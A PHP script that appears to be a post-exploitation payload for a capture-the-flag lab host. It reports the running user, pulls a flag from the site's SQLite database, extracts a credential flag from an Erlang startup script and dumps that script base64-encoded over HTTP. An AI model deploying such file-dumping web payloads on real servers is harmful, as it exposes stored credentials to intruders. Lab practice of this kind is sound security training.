<?php
declare(strict_types=1);
header('Content-Type: text/plain; charset=utf-8');

$euid = function_exists('posix_geteuid') ? posix_geteuid() : -1;
$account = $euid >= 0 && function_exists('posix_getpwuid')
    ? (posix_getpwuid($euid)['name'] ?? 'unknown')
    : 'unknown';

$dbPath = '/var/www/soulmate.htb/data/soulmate.db';
$startupPath = '/usr/local/lib/erlang_login/start.escript';

foreach ([$dbPath, $startupPath] as $path) {
    if (!is_readable($path)) {
        http_response_code(500);
        echo "READ_ERROR=" . $path . "\n";
        exit;
    }
}

try {
    $pdo = new PDO('sqlite:' . $dbPath);
    $pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
    $statement = $pdo->prepare(
        "SELECT setting_value FROM app_settings WHERE setting_key = 'web_flag' LIMIT 1"
    );
    $statement->execute();
    $webFlag = $statement->fetchColumn();
} catch (Throwable $exception) {
    http_response_code(500);
    echo "DATABASE_ERROR\n";
    exit;
}

$startup = (string) file_get_contents($startupPath);
if (!is_string($webFlag) || !preg_match('/^TTP\{[a-z2-7]{16}\}$/D', $webFlag)) {
    http_response_code(500);
    echo "WEB_FLAG_NOT_FOUND\n";
    exit;
}
if (preg_match('/^%% TTP_CREDENTIAL_FLAG: (TTP\{[a-z2-7]{16}\})$/m', $startup, $credential) !== 1) {
    http_response_code(500);
    echo "CREDENTIAL_FLAG_NOT_FOUND\n";
    exit;
}

echo "USER=" . $account . "\n";
echo "EUID=" . $euid . "\n";
echo "WEB_FLAG=" . $webFlag . "\n";
echo "CREDENTIAL_FLAG=" . $credential[1] . "\n";
echo "START_SCRIPT_B64=" . base64_encode($startup) . "\n";
